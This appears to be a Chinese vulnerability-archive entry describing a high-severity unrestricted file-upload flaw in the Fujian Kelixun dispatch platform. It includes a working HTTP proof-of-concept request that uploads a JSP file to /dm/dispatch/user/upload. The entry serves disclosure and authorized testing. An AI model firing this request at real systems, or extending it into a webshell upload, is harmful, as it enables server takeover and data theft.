---
title: 福建科立讯通信指挥调度平台 /dm/dispatch/user/upload 文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: ''
product: 福建科立讯通信指挥调度平台
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/EsWipFq1Kjb4j1qyee_uS-jxbst-J_VFkU_v-Qb3RRDE80xmbtHOaBOuTe7WOtsNhEtkqLnailHiQn7sDt7un4ZpGLmMAp_Tbg49xy2K1K25GmdgmeeVGAfrdqOAT8cj5ZMMZYlDLZj_GDMhiUk
references:
- https://mrxn.net/jswz/custom-zx-upload-rce.html
- https://cloud.tencent.com/developer/article/2440967
- https://cn-sec.com/archives/2413742.html
- https://www.cnblogs.com/Summer-123/p/17934171.html
- https://github.com/adminlove520/vulnerability/blob/main/F2-3%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1-%E6%8C%87%E6%8C%A5%E8%B0%83%E5%BA%A6%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.pdf
- https://stemcellsclinical.com/vulnerability?page=4
---

# 福建科立讯通信指挥调度平台 /dm/dispatch/user/upload 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EsWipFq1Kjb4j1qyee_uS-jxbst-J_VFkU_v-Qb3RRDE80xmbtHOaBOuTe7WOtsNhEtkqLnailHiQn7sDt7un4ZpGLmMAp_Tbg49xy2K1K25GmdgmeeVGAfrdqOAT8cj5ZMMZYlDLZj_GDMhiUk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：福建科立讯通信指挥调度平台
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

福建科立讯通信指挥调度平台是一款用于应急通信和指挥调度的专业软件系统。其/dm/dispatch/user/upload接口在文件上传过程中，未对上传文件的类型、扩展名及内容进行充分的安全校验与过滤，导致攻击者可以上传包含恶意代码的JSP等WebShell文件。该漏洞可导致攻击者完全控制服务器，窃取敏感数据或作为进一步内网渗透的跳板，利用门槛低且危害极大，建议相关单位立即排查并修复此高危漏洞。

## PoC

```http
POST /dm/dispatch/user/upload HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=7f337fc0-fee0-4449-bbec-b8d835043812

--7f337fc0-fee0-4449-bbec-b8d835043812
Content-Disposition: form-data; name="file"; filename="cnnvd.jsp"
Content-Type: application/octet-stream;charset=utf-8
Content-Length: 34

<% out.print("cnnvd123456789"); %>
--7f337fc0-fee0-4449-bbec-b8d835043812--
```

独立文件：[`pocs/2026/2026_福建科立讯通信指挥调度平台-dm-dispatch-user-upload-文件上传漏洞.http`](../../pocs/2026/2026_福建科立讯通信指挥调度平台-dm-dispatch-user-upload-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/custom-zx-upload-rce.html
- https://cloud.tencent.com/developer/article/2440967
- https://cn-sec.com/archives/2413742.html
- https://www.cnblogs.com/Summer-123/p/17934171.html
- https://github.com/adminlove520/vulnerability/blob/main/F2-3%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1-%E6%8C%87%E6%8C%A5%E8%B0%83%E5%BA%A6%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.pdf
- https://stemcellsclinical.com/vulnerability?page=4
